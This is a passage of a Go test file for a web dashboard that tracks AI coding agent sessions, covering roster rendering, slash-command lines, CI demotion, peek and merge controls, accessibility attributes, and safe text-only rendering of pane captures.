	a := dashboardData{Agents: []Agent{{SessionID: "s1", Branch: "main:/w", Cwd: "one", Status: statusWorking}}}
	b := dashboardData{Agents: []Agent{{SessionID: "s1", Branch: "main", Cwd: "/w:one", Status: statusWorking}}}
	if viewSignature(a) == viewSignature(b) {
		t.Error("signature collides across a field boundary: a delimiter in the data is being read as the delimiter")
	}
}

func TestHandleDashboard_ShowsLastCommand(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	now := time.Now().UTC()
	recent := now.Add(-2 * time.Minute).Format(time.RFC3339)
	// The session typed /git-rebase, then stopped. Its Doing is unrelated/empty, so
	// the slash command surfaces as a muted second line.
	insertEvent(db, Event{TS: now.Add(-5 * time.Minute).Format(time.RFC3339), SourceApp: "myapp", Branch: "fix-45",
		SessionID: "sess-cmd", EventType: "UserPromptSubmit", SlashCommand: "/git-rebase", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: recent, SourceApp: "myapp", Branch: "fix-45", SessionID: "sess-cmd",
		EventType: "Stop", Summary: "Stop", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if !strings.Contains(body, `<div class="lastcmd" title="last slash command">↳ /git-rebase</div>`) {
		t.Errorf("expected the slash command as a muted second line in:\n%s", body)
	}
}

func TestHandleDashboard_NoLastCommandLine(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	now := time.Now().UTC()
	recent := now.Add(-2 * time.Minute).Format(time.RFC3339)
	// A session that never ran a slash command renders no ↳ second line.
	insertEvent(db, Event{TS: recent, SourceApp: "myapp", Branch: "fix-45", SessionID: "sess-plain",
		EventType: "PreToolUse", ToolName: "Bash", Summary: "Bash: go build", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if strings.Contains(body, `class="lastcmd"`) {
		t.Errorf("a session with no slash command must not render a lastcmd line in:\n%s", body)
	}
}

func TestHandleDashboard_DedupesLastCommandAgainstSkill(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	now := time.Now().UTC()
	recent := now.Add(-2 * time.Minute).Format(time.RFC3339)
	// A skill-backed slash command: Doing is the skill name "code-review" (no slash)
	// and LastCommand is "/code-review". The ↳ line would merely duplicate line 1,
	// so it must be suppressed — while the skill still shows on line 1.
	insertEvent(db, Event{TS: now.Add(-4 * time.Minute).Format(time.RFC3339), SourceApp: "myapp", Branch: "fix-45",
		SessionID: "sess-skill", EventType: "UserPromptSubmit", SlashCommand: "/code-review", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: recent, SourceApp: "myapp", Branch: "fix-45", SessionID: "sess-skill",
		EventType: "PreToolUse", ToolName: "Skill", Summary: "Skill: code-review", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if !strings.Contains(body, "code-review") {
		t.Errorf("the skill should still show on line 1 in:\n%s", body)
	}
	if strings.Contains(body, "↳ /code-review") {
		t.Errorf("a skill-backed command must not duplicate as a ↳ line in:\n%s", body)
	}
}

func TestHandleDashboard_ItalicDoingWithLastCommand(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	now := time.Now().UTC()
	at := func(mins int) string { return now.Add(time.Duration(-mins) * time.Minute).Format(time.RFC3339) }
	// One session that ran the address-gh-review skill, typed /git-rebase, then
	// stopped. Stopped → status "waiting for you" → DoingActive false, so line 1
	// is the italic "last completed" variant; /git-rebase is distinct from
	// "/"+Doing, so the muted second line survives dedupe. The two must coexist.
	insertEvent(db, Event{TS: at(6), SourceApp: "myapp", Branch: "fix-45", SessionID: "sess-italic",
		EventType: "PreToolUse", ToolName: "Skill", Summary: "Skill: address-gh-review", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: at(4), SourceApp: "myapp", Branch: "fix-45", SessionID: "sess-italic",
		EventType: "UserPromptSubmit", SlashCommand: "/git-rebase", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: at(2), SourceApp: "myapp", Branch: "fix-45", SessionID: "sess-italic",
		EventType: "Stop", Summary: "Stop", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if !strings.Contains(body, `<em title="last completed">address-gh-review</em>`) {
		t.Errorf("expected italic last-completed line 1 in:\n%s", body)
	}
	if !strings.Contains(body, `<div class="lastcmd" title="last slash command">↳ /git-rebase</div>`) {
		t.Errorf("expected the muted slash-command second line alongside the italic line 1 in:\n%s", body)
	}
}

func TestHandleDashboard_RendersTmuxSession(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	now := time.Now().UTC().Format(time.RFC3339)
	insertEvent(db, Event{TS: now, SourceApp: "myapp", Branch: "fix-1710", TmuxSession: "roster-colors",
		SessionID: "sess-a", EventType: "Stop", Summary: "Stop", PayloadJSON: "{}"})

	// The activity table (<th>events</th>) is debug-gated.
	body := getBody(t, db, "/?debug=1")
	for _, want := range []string{
		"roster-colors",    // the disambiguating name appears (activity table)
		"fix-1710",         // branch shown in its own column
		"<th>session</th>", // activity table's session-name column
		"<th>branch</th>",  // roster keeps a distinct branch column
		"<th>events</th>",  // activity table renders
		"<th>id</th>",      // the renamed session-id chip column
	} {
		if !strings.Contains(body, want) {
			t.Errorf("missing %q in dashboard:\n%s", want, body)
		}
	}
	// The branch is its own column, not a dimmed sub-label stacked under the name.
	if strings.Contains(body, `<span class="sub">`) {
		t.Errorf("stacked branch sub-label should be gone:\n%s", body)
	}
}

func TestDemotePendingCI(t *testing.T) {
	agents := []Agent{
		{SessionID: "needs", Status: statusNeedsYou, StatusRank: 1, CI: "pending"},
		{SessionID: "waiting", Status: statusWaiting, StatusRank: 0, CI: "pending"},
		{SessionID: "soft", Status: statusWaiting, StatusRank: 0, CI: "soft-failing"},                                   // still mergeable
		{SessionID: "approval", Status: statusApproval, StatusRank: 1, CI: "pending"},                                   // a real prompt: untouched
		{SessionID: "needs-green", Status: statusNeedsYou, StatusRank: 1, CI: "green"},                                  // CI not pending: untouched
		{SessionID: "working", Status: statusWorking, StatusRank: 5, CI: "pending"},                                     // not an alert: untouched
		{SessionID: "needs-nocheck", Status: statusNeedsYou, StatusRank: 1, CI: ""},                                     // no CI info: untouched
		{SessionID: "queued", Status: statusWaiting, StatusRank: 0, CI: "green", CIQueue: "queued"},                     // the queue has the next move
		{SessionID: "queue-failing", Status: statusWaiting, StatusRank: 0, CI: "green", CIQueue: "queue-failing"},       // the queue section never alerts (#219)
		{SessionID: "queue-stuck", Status: statusWaiting, StatusRank: 0, CI: "green", CIQueue: "queued", CIQueueETA: 1}, // stalled: only its pill says so
		{SessionID: "queue-approval", Status: statusApproval, StatusRank: 1, CIQueue: "queued"},                         // even a prompt, once queued
		{SessionID: "queue-working", Status: statusWorking, StatusRank: 5, CIQueue: "queued"},                           // not an alert: untouched
		{SessionID: "merged", Status: statusNeedsYou, StatusRank: 1, CIDone: "merged"},                                  // finished PR: nothing to act on
		{SessionID: "shell-stuck", Status: statusShellStuck, StatusRank: 1, CI: "pending"},                              // a hung shell is not the CI's to wait out
		{SessionID: "queue-shell-stuck", Status: statusShellStuck, StatusRank: 1, CIQueue: "queued"},                    // queued: relaxed, keeping its shell badge
	}
	demotePendingCI(agents)
	got := map[string]Agent{}
	for _, a := range agents {
		got[a.SessionID] = a
	}
	for _, id := range []string{"needs", "waiting", "soft", "queued", "queue-failing", "queue-stuck", "queue-approval", "merged"} {
		if a := got[id]; a.Status != statusBackground || a.StatusRank != rankBackground {
			t.Errorf("%s should demote to %q rank %d, got %q rank %d", id, statusBackground, rankBackground, a.Status, a.StatusRank)
		}
	}
	if a := got["approval"]; a.Status != statusApproval {
		t.Errorf("a permission prompt must survive pending CI, got %q", a.Status)
	}
	if a := got["queue-working"]; a.Status != statusWorking {
		t.Errorf("a working queued row must be untouched, got %q", a.Status)
	}
	if a := got["needs-green"]; a.Status != statusNeedsYou {
		t.Errorf("green CI must not demote, got %q", a.Status)
	}
	if a := got["working"]; a.Status != statusWorking {
		t.Errorf("non-alert working row must be untouched, got %q", a.Status)
	}
	if a := got["shell-stuck"]; a.Status != statusShellStuck || a.StatusRank != 1 {
		t.Errorf("a stuck shell must survive pending CI, got %q rank %d", a.Status, a.StatusRank)
	}
	if a := got["queue-shell-stuck"]; a.Status != statusSubagents || a.StatusRank != rankBackground {
		t.Errorf("a queued stuck shell should relax to %q rank %d, got %q rank %d", statusSubagents, rankBackground, a.Status, a.StatusRank)
	}
	if a := got["needs-nocheck"]; a.Status != statusNeedsYou {
		t.Errorf("row with no CI info must be untouched, got %q", a.Status)
	}
}

// agentHeading is the roster heading's opening for n agents, singular for 1 as the template renders it.
func agentHeading(n int) string {
	if n == 1 {
		return "<h2>1 Agent (live"
	}
	return fmt.Sprintf("<h2>%d Agents (live", n)
}

func getBody(t *testing.T, db *sql.DB, target string) string {
	t.Helper()
	req := httptest.NewRequest(http.MethodGet, target, nil)
	rec := httptest.NewRecorder()
	handleDashboard(rec, req, db, newCICache(nil), &peekConfig{cache: newPaneCache()}, &actionConfig{}, false)
	if rec.Code != http.StatusOK {
		t.Fatalf("status=%d", rec.Code)
	}
	return rec.Body.String()
}

// goneWriter is a client that disconnected: every Write fails. It counts
// WriteHeader calls, including the implicit one the first Write makes.
type goneWriter struct {
	h       http.Header
	headers int
}

func (g *goneWriter) Header() http.Header { return g.h }
func (g *goneWriter) WriteHeader(int)     { g.headers++ }
func (g *goneWriter) Write([]byte) (int, error) {
	if g.headers == 0 {
		g.headers++
	}
	return 0, fmt.Errorf("client gone")
}

// A client that drops mid-response must not provoke a second WriteHeader
// ("superfluous response.WriteHeader" in the serve log).
func TestHandleDashboardClientGoneWritesHeaderOnce(t *testing.T) {
	db, err := openDB(filepath.Join(t.TempDir(), "events.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	w := &goneWriter{h: http.Header{}}
	handleDashboard(w, httptest.NewRequest(http.MethodGet, "/", nil), db, newCICache(nil), &peekConfig{cache: newPaneCache()}, &actionConfig{}, false)
	if w.headers != 1 {
		t.Errorf("WriteHeader called %d times, want 1", w.headers)
	}
}

// The peek control renders only when the feature is enabled AND the row's pane is
// live. buildDashboardData sets LiveTmux; here we assert the template gate by
// rendering the content template directly.
func TestContentTemplate_PeekControlGated(t *testing.T) {
	base := dashboardData{
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", LiveTmux: true,
		}},
	}

	render := func(d dashboardData) string {
		var buf bytes.Buffer
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
			t.Fatal(err)
		}
		return buf.String()
	}

	on := base
	on.PeekEnabled = true
	if !strings.Contains(render(on), `data-pane="%3"`) {
		t.Error("enabled + live: expected a peek control with data-pane=%3")
	}

	off := base // PeekEnabled false
	if strings.Contains(render(off), `data-pane=`) {
		t.Error("disabled: expected no peek control")
	}
}

// The peek button carries the row's server-resolved repo for linking the
// capture's footer "PR #N", and omits the attribute when none was resolved so
// the client has nothing to link against.
func TestContentTemplate_PeekRepoAttr(t *testing.T) {
	render := func(repo string) string {
		var buf bytes.Buffer
		d := dashboardData{PeekEnabled: true, Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			TmuxPane: "%3", LiveTmux: true, Repo: repo,
		}}}
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
			t.Fatal(err)
		}
		return buf.String()
	}
	if !strings.Contains(render("oalders/clodhopper"), `data-peek="s1" data-repo="oalders/clodhopper"`) {
		t.Error("expected data-repo on the peek button when Repo is set")
	}
	if strings.Contains(render(""), `data-repo=`) {
		t.Error("expected no data-repo when Repo is empty")
	}
}

// Pane capture is untrusted terminal text: renderCapture must build it from text
// nodes (never parsed as markup) and the footer PR link it adds must open with
// rel="noopener noreferrer" so github.com gets no window.opener handle.
func TestDashboardRenderCaptureTextOnly(t *testing.T) {
	body := renderDashboard(t, dashboardData{})
	i := strings.Index(body, "function renderCapture(")
	j := strings.Index(body, "window.__ckRenderCapture = renderCapture;")
	if i < 0 || j < i {
		t.Fatal("renderCapture missing")
	}
	fn := body[i:j]
	if regexp.MustCompile(`(?i)innerHTML|insertAdjacentHTML|outerHTML`).MatchString(fn) {
		t.Error("renderCapture must never parse capture text as HTML")
	}
	if !strings.Contains(fn, `a.rel = 'noopener noreferrer';`) {
		t.Error(`the PR link must carry rel="noopener noreferrer"`)
	}
}

// The shared controls cell must exist under peek alone (merge off) — a state that
// was impossible before the session/controls columns were folded together, when
// the actions cell only rendered under --enable-merge. With peek on and merge off
// the cell renders and holds the ⤢ peek button (and no merge toggle).
func TestContentTemplate_ControlsCellRendersUnderPeekAlone(t *testing.T) {
	d := dashboardData{
		PeekEnabled: true,
		ExecEnabled: false,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", LiveTmux: true,
		}},
	}
	var buf bytes.Buffer
	if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
		t.Fatal(err)
	}
	html := buf.String()

	if !strings.Contains(html, `<td class="actions" data-label="actions">`) {
		t.Fatalf("peek on, merge off: expected a controls cell to render:\n%s", html)
	}
	// The controls cell holds the peek button.
	cellStart := strings.Index(html, `<td class="actions"`)
	cell := html[cellStart : cellStart+strings.Index(html[cellStart:], "</td>")]
	if !strings.Contains(cell, `class="peek" data-pane="%3"`) {
		t.Errorf("controls cell must hold the peek button:\n%s", cell)
	}
	// No merge toggle when merge is off.
	if strings.Contains(cell, "actbtn") {
		t.Errorf("merge off: no actbtn toggle should render:\n%s", cell)
	}
	// The session column is restored, and the shared controls column is present too.
	if !strings.Contains(html, "<th>session</th>") {
		t.Errorf("session header column must render:\n%s", html)
	}
	if !strings.Contains(html, "<th>actions</th>") {
		t.Errorf("peek on: controls (actions) header column must render:\n%s", html)
	}
}

// With neither peek nor merge enabled (the default read-only layout), the shared
// controls column must not exist at all — no <th>actions</th> header and no
// <td class="actions"> body cell — so header and body column counts stay in
// lockstep. This is the fourth gating permutation; the peek-only, merge-only, and
// both cases are covered elsewhere.
func TestContentTemplate_ControlsColumnAbsentWhenNeitherEnabled(t *testing.T) {
	d := dashboardData{
		PeekEnabled: false,
		ExecEnabled: false,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", LiveTmux: true,
		}},
	}
	var buf bytes.Buffer
	if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
		t.Fatal(err)
	}
	html := buf.String()

	if strings.Contains(html, "<th>actions</th>") {
		t.Errorf("neither peek nor merge: controls header column must be absent:\n%s", html)
	}
	if strings.Contains(html, `<td class="actions"`) {
		t.Errorf("neither peek nor merge: controls body cell must be absent:\n%s", html)
	}
	// The session column is independent of the controls column, so it renders even
	// when neither peek nor merge is on.
	if !strings.Contains(html, "<th>session</th>") {
		t.Errorf("session header column must render regardless of controls gating:\n%s", html)
	}
	if !strings.Contains(html, `<td class="tmux" data-label="session"`) {
		t.Errorf("session body cell must render regardless of controls gating:\n%s", html)
	}
}

// #87 dropped the desktop session column, but the phone card has no column to
// fall back on, so the tmux session name rides along as a muted .tmuxname suffix
// inside the roster branch cell (CSS hides it on the desktop table, reveals it on
// the ≤640px card). Assert the span carries the session name when present and is
// absent when there is no tmux session.
func TestContentTemplate_TmuxNameRidesAlongInBranchCell(t *testing.T) {
	render := func(session string) string {
		d := dashboardData{Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			Branch: "fix-85", TmuxSession: session,
		}}}
		var buf bytes.Buffer
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
			t.Fatal(err)
		}
		return buf.String()
	}

	withName := render("clodhopper-fix-85")
	// The span lives inside the branch cell and carries the tmux session name.
	branchStart := strings.Index(withName, `<td class="branch"`)
	if branchStart < 0 {
		t.Fatalf("no branch cell rendered:\n%s", withName)
	}
	branchCell := withName[branchStart : branchStart+strings.Index(withName[branchStart:], "</td>")]
	if !strings.Contains(branchCell, `class="tmuxname"`) {
		t.Errorf("branch cell must carry a .tmuxname suffix span:\n%s", branchCell)
	}
	if !strings.Contains(branchCell, "clodhopper-fix-85") {
		t.Errorf("branch cell must carry the tmux session name:\n%s", branchCell)
	}
	// A visually-hidden cue tells screen readers this is a session name.
	if !strings.Contains(branchCell, `<span class="ck-sr">session </span>`) {
		t.Errorf("branch cell must carry a ck-sr \"session \" prefix:\n%s", branchCell)
	}
	// The inert data-label (only td::before consumes it) must be gone.
	if strings.Contains(branchCell, `data-label="session"`) {
		t.Errorf("tmuxname span must not carry an inert data-label:\n%s", branchCell)
	}

	// No tmux session → no dangling empty span.
	if got := render(""); strings.Contains(got, "tmuxname") {
		t.Errorf("no tmux session: .tmuxname span must not render:\n%s", got)
	}
}

// The desktop roster restores the tmux session name as its own last column (a
// flexible, width-less <col> that soaks up the leftover table width). It renders
// independently of peek/merge, carries the full name in a title for hover, and
// falls back to "—" when a row has no tmux session.
func TestContentTemplate_SessionColumnRendersOnDesktop(t *testing.T) {
	render := func(session string) string {
		d := dashboardData{Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			Branch: "fix-87", TmuxSession: session,
		}}}
		var buf bytes.Buffer
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
			t.Fatal(err)
		}
		return buf.String()
	}

	// With a name: the header column and the body cell (carrying the name + title)
	// both render, with no peek/merge enabled.
	withName := render("clodhopper-fix-87")
	if !strings.Contains(withName, "<th>session</th>") {
		t.Errorf("session header column must render on the desktop roster:\n%s", withName)
	}
	if !strings.Contains(withName, `<td class="tmux" data-label="session" title="clodhopper-fix-87">clodhopper-fix-87</td>`) {
		t.Errorf("session cell must carry the tmux name and a hover title:\n%s", withName)
	}

	// No tmux session: the cell still renders, showing the "—" fallback and no title.
	blank := render("")
	if !strings.Contains(blank, `<td class="tmux" data-label="session">—</td>`) {
		t.Errorf("no tmux session: session cell must show the — fallback:\n%s", blank)
	}
}

// The shared controls cell wraps its buttons (peek + merge toggle) in an inner
// .ctrlwrap flex wrapper, NOT directly on the <td>. A display:flex <td> drops out
// of the table's border-collapse and paints its own bottom border as an orphaned
// bar under the controls column (worse on hover). Keeping the <td> a plain cell —
// with the flex on .ctrlwrap — collapses the border like every other column, so
// this guards against a regression back to flex-on-<td>.
func TestContentTemplate_ControlsCellUsesInnerFlexWrapper(t *testing.T) {
	var buf bytes.Buffer
	d := dashboardData{
		PeekEnabled: true,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", LiveTmux: true,
		}},
	}
	if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
		t.Fatal(err)
	}
	html := buf.String()

	// The controls cell wraps its buttons, so the <td> itself carries no flex.
	if !strings.Contains(html, `<td class="actions" data-label="actions"><div class="ctrlwrap">`) {
		t.Errorf("controls cell must wrap its content in <div class=\"ctrlwrap\">:\n%s", html)
	}
	// The peek button must be inside that wrapper (before the wrapper closes).
	i := strings.Index(html, `<div class="ctrlwrap">`)
	j := strings.Index(html, `</div></td>`)
	if i < 0 || j < 0 || j < i || !strings.Contains(html[i:j], `class="peek"`) {
		t.Errorf("peek button must render inside the .ctrlwrap wrapper:\n%s", html)
	}
}

// The session-action buttons (monitor ci / + watcher) are gated on pane
// PRESENCE, not on --pane-peek: handleAction accepts monitor-ci/new-monitor
// whenever --enable-merge is on, so the buttons must render under merge alone
// (peek off) for any row that recorded a pane. Gating on LiveTmux (which is only
// populated when peek is enabled) would hide buttons the backend would accept.
func TestContentTemplate_SessionActionsGatedOnPaneNotPeek(t *testing.T) {
	render := func(d dashboardData) string {
		var buf bytes.Buffer
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
			t.Fatal(err)
		}
		return buf.String()
	}

	// Merge on, peek OFF, a row that has a pane but LiveTmux false (as it would be
	// when the peek liveness cache never ran because peek is disabled).
	withPane := dashboardData{
		ExecEnabled: true,
		PeekEnabled: false,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Branch: "feature", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", HasPane: true, LiveTmux: false,
		}},
	}
	html := render(withPane)
	if !strings.Contains(html, `data-action="monitor-ci"`) {
		t.Errorf("merge on + pane present: expected the monitor-ci button:\n%s", html)
	}
	if !strings.Contains(html, `data-action="new-monitor"`) {
		t.Errorf("merge on + pane present: expected the + watcher button:\n%s", html)
	}
	// The peek control itself stays gated on PeekEnabled — no ⤢ when peek is off.
	if strings.Contains(html, `class="peek"`) {
		t.Errorf("peek off: peek control must not render:\n%s", html)
	}

	// A row with no pane has nothing live to target, so the session buttons drop
	// even under merge; the PR form still renders.
	noPane := withPane
	noPane.Agents = []Agent{{
		SessionID: "s2", SourceApp: "app", Branch: "feature", Status: statusWaiting,
		HasPane: false,
	}}
	html = render(noPane)
	if strings.Contains(html, `data-action="monitor-ci"`) {
		t.Errorf("no pane: session-action buttons must not render:\n%s", html)
	}
	if !strings.Contains(html, `class="pract prrun"`) {
		t.Errorf("no pane: PR form should still render:\n%s", html)
	}
}

// The session + PR actions are hidden behind a disclosure by default: the roster
// cell shows only a "⋯ actions" toggle, and the clusters live in a separate
// panel row that is `hidden` until the toggle is pressed. This mirrors the design
// (Roster.jsx), where the always-visible form would otherwise multiply row height.
func TestContentTemplate_ActionsHiddenBehindDisclosure(t *testing.T) {
	d := dashboardData{
		ExecEnabled: true,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Branch: "feature", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", HasPane: true,
		}},
	}
	var buf bytes.Buffer
	if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
		t.Fatal(err)
	}
	html := buf.String()

	// The actions cell is just the toggle, collapsed by default.
	if !strings.Contains(html, `class="actbtn" data-actions="s1" aria-expanded="false"`) {
		t.Errorf("expected a collapsed ⋯ actions toggle in the actions cell:\n%s", html)
	}
	// The panel row exists and is hidden until the toggle opens it.
	if !strings.Contains(html, `<tr class="actrow" hidden id="actrow-s1" data-actions-row="s1">`) {
		t.Errorf("expected a hidden actions panel row:\n%s", html)
	}
	// The toggle is linked to the panel it controls.
	if !strings.Contains(html, `aria-controls="actrow-s1"`) {
		t.Errorf("expected the toggle to reference its panel via aria-controls:\n%s", html)
	}

	// The form must NOT sit in the visible actions <td> — it belongs in the hidden
	// panel row. Isolate the cell and assert the clusters are absent from it.
	cellStart := strings.Index(html, `<td class="actions"`)
	if cellStart == -1 {
		t.Fatalf("no actions cell rendered:\n%s", html)
	}
	cell := html[cellStart : cellStart+strings.Index(html[cellStart:], "</td>")]
	if strings.Contains(cell, "prrun") || strings.Contains(cell, "monitor-ci") {
		t.Errorf("actions must be hidden behind the toggle, not inline in the cell:\n%s", cell)
	}
	// And they DO live inside the hidden panel row.
	rowStart := strings.Index(html, `<tr class="actrow" hidden`)
	if rowStart == -1 {
		t.Fatalf("no actions panel row rendered:\n%s", html)
	}
	panel := html[rowStart:]
	if !strings.Contains(panel, `class="pract prrun"`) || !strings.Contains(panel, `data-action="monitor-ci"`) {
		t.Errorf("PR form + session buttons must render inside the hidden panel row:\n%s", panel)
	}
}

// With peek AND merge both on for a live pane, a row emits three consecutive
// sibling rows: the main roster row, its panerow, then its actrow. The disclosure
// JS (mainRowOf/closeOtherPanels) walks these siblings to enforce that peek and
// actions are mutually exclusive per row, so their ordering and adjacency is a
// load-bearing contract — reordering or inserting a row between them would break
// mutual exclusion silently, with no other test rendering peek + merge together.
func TestContentTemplate_PanelRowsAdjacentToMainRow(t *testing.T) {
	d := dashboardData{
		ExecEnabled: true, PeekEnabled: true,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Branch: "feature", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", HasPane: true, LiveTmux: true,
		}},
	}
	var buf bytes.Buffer
	if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
		t.Fatal(err)
	}
	html := buf.String()

	iToggle := strings.Index(html, `data-actions="s1"`) // in the main row's actions cell
	paneOpen := `<tr class="panerow"`
	actOpen := `<tr class="actrow"`
	iPane := strings.Index(html, paneOpen)
	iAct := strings.Index(html, actOpen)
	if iToggle == -1 || iPane == -1 || iAct == -1 {
		t.Fatalf("expected main-row toggle, panerow, and actrow all rendered:\n%s", html)
	}
	if iToggle >= iPane || iPane >= iAct {
		t.Fatalf("expected order main-row (%d) < panerow (%d) < actrow (%d):\n%s", iToggle, iPane, iAct, html)
	}
	// Between the main row's toggle and the panerow: exactly the main row's own
	// </tr> and no other row opening — i.e. the panerow directly follows.
	mid1 := html[iToggle:iPane]
	if strings.Count(mid1, "</tr>") != 1 || strings.Count(mid1, "<tr ") != 0 {
		t.Errorf("panerow must immediately follow the main row (intervening rows):\n%s", html[iToggle:iAct])
	}
	// Between the panerow's opening and the actrow: exactly the panerow's own </tr>
	// and no other row opening — i.e. the actrow directly follows the panerow.
	mid2 := html[iPane+len(paneOpen) : iAct]
	if strings.Count(mid2, "</tr>") != 1 || strings.Count(mid2, "<tr ") != 0 {
		t.Errorf("actrow must immediately follow the panerow (intervening rows):\n%s", html[iToggle:iAct])
	}
}

// The tmux session name is no longer a visible roster column, but it must not
// vanish entirely: it is preserved in the peek button's title attribute so it is
// still discoverable on hover. This guards that the name survives the column
// removal rather than being dropped.
func TestContentTemplate_SessionNamePreservedInPeekTitle(t *testing.T) {
	d := dashboardData{
		PeekEnabled: true,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			TmuxSession: "nono redirect buildx state to the worktree",
			TmuxPane:    "%2310", LiveTmux: true,
		}},
	}
	var buf bytes.Buffer
	if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
		t.Fatal(err)
	}
	html := buf.String()

	// The session name lives in the peek button's title, ahead of the peek hint.
	want := `class="peek" data-pane="%2310" data-peek="s1" aria-expanded="false" aria-controls="panerow-s1" aria-label="show pane for nono redirect buildx state to the worktree" title="nono redirect buildx state to the worktree — show this pane's last lines"`
	if !strings.Contains(html, want) {
		t.Fatalf("session name must be preserved in the peek button title:\n%s", html)
	}
	// The removed session column leaves no .sessname/.sessline behind.
	if strings.Contains(html, "sessname") || strings.Contains(html, "sessline") {
		t.Errorf("removed session cell markup (sessname/sessline) must not render:\n%s", html)
	}
}

// The peek panerow and merge actrow span the whole roster width with a colspan.
// The base roster is 8 always-on columns (CI, launcher, branch, app, status,
// doing, idle, session) plus one shared controls column whenever peek OR merge is
// on. The id and mem columns are debug-gated, so they add two only under ?debug=1. A
// panerow only exists when peek is on, so the controls column is always present:
// the panerow spans 9 at rest and 11 in debug mode. Likewise the actrow
// (merge-only). A stale colspan would mis-span the table, so each expected count
// is also checked against the rendered header row's <th> count.
func TestContentTemplate_PanelRowColspanTracksControlsColumn(t *testing.T) {
	render := func(d dashboardData) string {
		var buf bytes.Buffer
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
			t.Fatal(err)
		}
		return buf.String()
	}
	base := dashboardData{
		PeekEnabled: true,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", LiveTmux: true, HasPane: true,
		}},
	}

	// wantColspan asserts the panel rows carry exactly `n` and no other colspan,
	// and that `n` is the number of header cells the roster actually renders.
	wantColspan := func(t *testing.T, got string, n int, ctx string) {
		t.Helper()
		_, rest, _ := strings.Cut(got, `<table class="roster`)
		head, _, _ := strings.Cut(rest, "</thead>")
		if ths := strings.Count(head, "<th>") + strings.Count(head, "<th "); ths != n {
			t.Errorf("%s: roster renders %d header cells, want %d", ctx, ths, n)
		}
		for _, c := range []int{8, 9, 10, 11} {
			marker := fmt.Sprintf(`colspan="%d"`, c)
			if c == n {
				if !strings.Contains(got, marker) {
					t.Errorf("%s: panel rows must span %d columns:\n%s", ctx, n, got)
				}
			} else if strings.Contains(got, marker) {
				t.Errorf("%s: unexpected colspan %d (want %d):\n%s", ctx, c, n, got)
			}
		}
	}

	// Peek on, merge off: 8 base cols (incl. the launcher col) + controls col
	// (holds the peek button) → panerow spans 9 at rest.
	off := base
	off.ExecEnabled = false
	wantColspan(t, render(off), 9, "peek on, merge off")

	// Debug adds the id and mem columns, so the same row spans 11.
	dbg := off
	dbg.Debug = true
	wantColspan(t, render(dbg), 11, "peek on, merge off, debug")

	// Peek on + merge on: both panerow and actrow span 9 at rest.
	on := base
	on.ExecEnabled = true
	wantColspan(t, render(on), 9, "peek on + merge on")

	// Peek OFF + merge on: no panerow (peek gates it), but the merge actrow still
	// spans 9 — the controls column is present under merge alone.
	mergeOnly := dashboardData{
		ExecEnabled: true,
		PeekEnabled: false,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting, HasPane: true,
		}},
	}
	wantColspan(t, render(mergeOnly), 9, "merge on, peek off")
}

// The peek button's accessible name must carry the tmux session, not just the
// bare "⤢" glyph: title alone is not a reliable accessible name, so an explicit
// aria-label mirrors the actbtn/copycwd pattern. And in peek-only mode a row with
// no live pane emits neither the peek button nor a merge toggle, so the controls
// cell must fall back to the roster's "—" convention instead of an empty wrapper.
func TestContentTemplate_PeekControlsCellA11yAndEmptyState(t *testing.T) {
	render := func(d dashboardData) string {
		var buf bytes.Buffer
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
			t.Fatal(err)
		}
		return buf.String()
	}

	// Live pane, peek on: the peek button names its session in aria-label.
